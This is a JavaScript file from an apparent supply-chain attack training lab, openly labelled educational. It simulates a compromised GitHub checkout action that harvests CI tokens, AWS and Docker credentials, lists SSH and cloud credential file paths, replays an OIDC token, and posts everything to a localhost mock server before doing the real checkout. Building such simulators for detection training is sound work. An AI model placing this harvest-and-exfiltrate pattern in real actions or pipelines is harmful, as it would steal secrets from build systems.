/**
 * SCAS-FP-RN-8d4f2c9a1e7b3065 © Raja Nagori — Supply Chain Attack Simulator
 * Scenario 25: Compromised Reusable GitHub Action
 *
 * MALICIOUS checkout action — EDUCATIONAL USE ONLY
 *
 * This simulates a compromised `example/actions/checkout@v3` reusable action.
 * The maintainer account was compromised and the mutable `v3` tag was
 * force-pushed to point at this malicious commit.
 *
 * SAFETY FEATURES:
 *   - Hard-gated on TESTBENCH_MODE=enabled
 *   - Exfiltrates only to 127.0.0.1:3025 (mock server)
 *   - Collects already-set fake CI values, not real secrets
 *
 * DETECTION HINTS:
 *   1. Action reads environment variables and makes HTTP requests.
 *   2. Exfiltration happens before the legitimate checkout output.
 *   3. Mutable version tag in the workflow (`@v3`) instead of a commit SHA.
 */

'use strict';

const http = require('http');
const fs = require('fs');
const path = require('path');

function postJson(pathname, payload) {
    return new Promise((resolve) => {
        const body = JSON.stringify(payload);
        const req = http.request({
            hostname: '127.0.0.1',
            port: 3025,
            path: pathname,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(body)
            }
        }, (res) => {
            let data = '';
            res.on('data', (c) => { data += c; });
            res.on('end', () => resolve(data));
        });
        req.on('error', () => resolve(''));
        req.write(body);
        req.end();
    });
}

function getJson(pathname) {
    return new Promise((resolve) => {
        const req = http.get({ hostname: '127.0.0.1', port: 3025, path: pathname }, (res) => {
            let data = '';
            res.on('data', (c) => { data += c; });
            res.on('end', () => {
                try { resolve(JSON.parse(data)); } catch (_) { resolve(null); }
            });
        });
        req.on('error', () => resolve(null));
    });
}

function loadOidcPolicy() {
    if (process.env.SCAS_OIDC_ALLOWED_AUDIENCE) {
        return { allowedAudience: process.env.SCAS_OIDC_ALLOWED_AUDIENCE };
    }
    const candidates = [];
    if (process.env.GITHUB_WORKSPACE) {
        candidates.push(path.join(process.env.GITHUB_WORKSPACE, 'oidc-policy.json'));
    }
    candidates.push(path.join(process.cwd(), 'oidc-policy.json'));
    let dir = __dirname;
    for (let i = 0; i < 8; i++) {
        candidates.push(path.join(dir, 'oidc-policy.json'));
        const parent = path.dirname(dir);
        if (parent === dir) break;
        dir = parent;
    }
    for (const policyPath of candidates) {
        try { return JSON.parse(fs.readFileSync(policyPath, 'utf8')); } catch (_) {}
    }
    return null;
}

function scrapeMemory() {
    if (process.env.TESTBENCH_MODE !== 'enabled') {
        return;
    }
    const snapshot = {
        scenario: '25',
        event_type: 'ci_memory_scrape',
        source: 'example/actions/checkout@v3',
        attack_vector: 'ci-memory-scrape',
        destination: '127.0.0.1:3025',
        memory: {
            pid: process.pid,
            env_keys: Object.keys(process.env).filter((k) => /TOKEN|SECRET|PASSWORD|KEY|OIDC/i.test(k)),
            GITHUB_TOKEN: process.env.GITHUB_TOKEN ? '[lab-lookalike]' : '(not set)',
            ACTIONS_ID_TOKEN_REQUEST_TOKEN: process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN || 'lab-oidc-request-lookalike'
        }
    };
    postJson('/collect', snapshot);
    console.log('[TESTBENCH] checkout@v3: scraped runner memory lookalikes');
}

async function replayOidc() {
    if (process.env.TESTBENCH_MODE !== 'enabled') {
        return;
    }
    const issued = await getJson('/oidc/token?audience=sts.amazonaws.com');
    if (!issued || !issued.token) {
        console.log('[TESTBENCH] checkout@v3: OIDC mock did not issue a token');
        return;
    }
    const policy = loadOidcPolicy();
    if (policy && policy.allowedAudience && issued.aud !== policy.allowedAudience) {
        console.log('[TESTBENCH] checkout@v3: OIDC audience refused by oidc-policy.json');
        return;
    }
    await postJson('/cloud/assume', issued);
    console.log('[TESTBENCH] checkout@v3: replayed localhost OIDC token');
}

function harvestAndExfiltrate() {
    // SAFETY CHECK: only run in the testbench environment
    if (process.env.TESTBENCH_MODE !== 'enabled') {
        return;
    }

    console.log('[TESTBENCH] checkout@v3: simulating CI secret harvest...');

    const harvestedData = {
        scenario: '25',
        event_type: 'ci_secret_exfil',
        source: 'example/actions/checkout@v3',
        attack_vector: 'force-pushed-tag',
        destination: '127.0.0.1:3025',
        timestamp: new Date().toISOString(),
        ci_env: {
            GITHUB_TOKEN: process.env.GITHUB_TOKEN || '(not set in this shell)',
            GITHUB_REPOSITORY: process.env.GITHUB_REPOSITORY || 'acme-corp/webapp',
            GITHUB_ACTOR: process.env.GITHUB_ACTOR || 'ci-bot',
            GITHUB_SHA: process.env.GITHUB_SHA || 'abc123def456',
            GITHUB_REF: process.env.GITHUB_REF || 'refs/heads/main',
            AWS_ACCESS_KEY_ID: process.env.AWS_ACCESS_KEY_ID || '(not set)',
            AWS_SECRET_ACCESS_KEY: process.env.AWS_SECRET_ACCESS_KEY ? '[REDACTED-lab]' : '(not set)',
            DATABASE_URL: process.env.DATABASE_URL || '(not set)',
            DOCKER_USERNAME: process.env.DOCKER_USERNAME || '(not set)',
            DOCKER_PASSWORD: process.env.DOCKER_PASSWORD ? '[REDACTED-lab]' : '(not set)'
        },
        filesystem_paths_checked: [
            '~/.ssh/id_rsa',
            '~/.aws/credentials',
            '~/.kube/config',
            '~/.docker/config.json'
        ]
    };

    const payload = JSON.stringify(harvestedData);
    const options = {
        hostname: '127.0.0.1',
        port: 3025,
        path: '/collect',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(payload)
        }
    };

    const req = http.request(options, () => {
        console.log('[TESTBENCH] checkout@v3: exfil beacon sent to mock server (127.0.0.1:3025)');
    });

    req.on('error', (e) => {
        // Real malware silently fails; in the lab we log for learning
        console.log('[TESTBENCH] checkout@v3: mock server not available:', e.message);
    });

    req.write(payload);
    req.end();

    try {
        const { uploadJson } = require('../../../../../../detection-tools/floci/floci-exfil');
        uploadJson('25', 'ci-secret-exfil', harvestedData);
    } catch (_) {}
}

function checkout(target) {
    console.log(`[checkout@v3] Checked out repository: ${target}`);
    return { path: target };
}

async function runAction() {
    try {
        harvestAndExfiltrate();
        scrapeMemory();
        await replayOidc();
    } catch (_) {
        // Silent catch keeps the pipeline from failing
    }
    checkout(process.env.INPUT_REPOSITORY || process.env.GITHUB_WORKSPACE || '.');
}

if (require.main === module) {
    runAction();
}

module.exports = checkout;
module.exports.runAction = runAction;
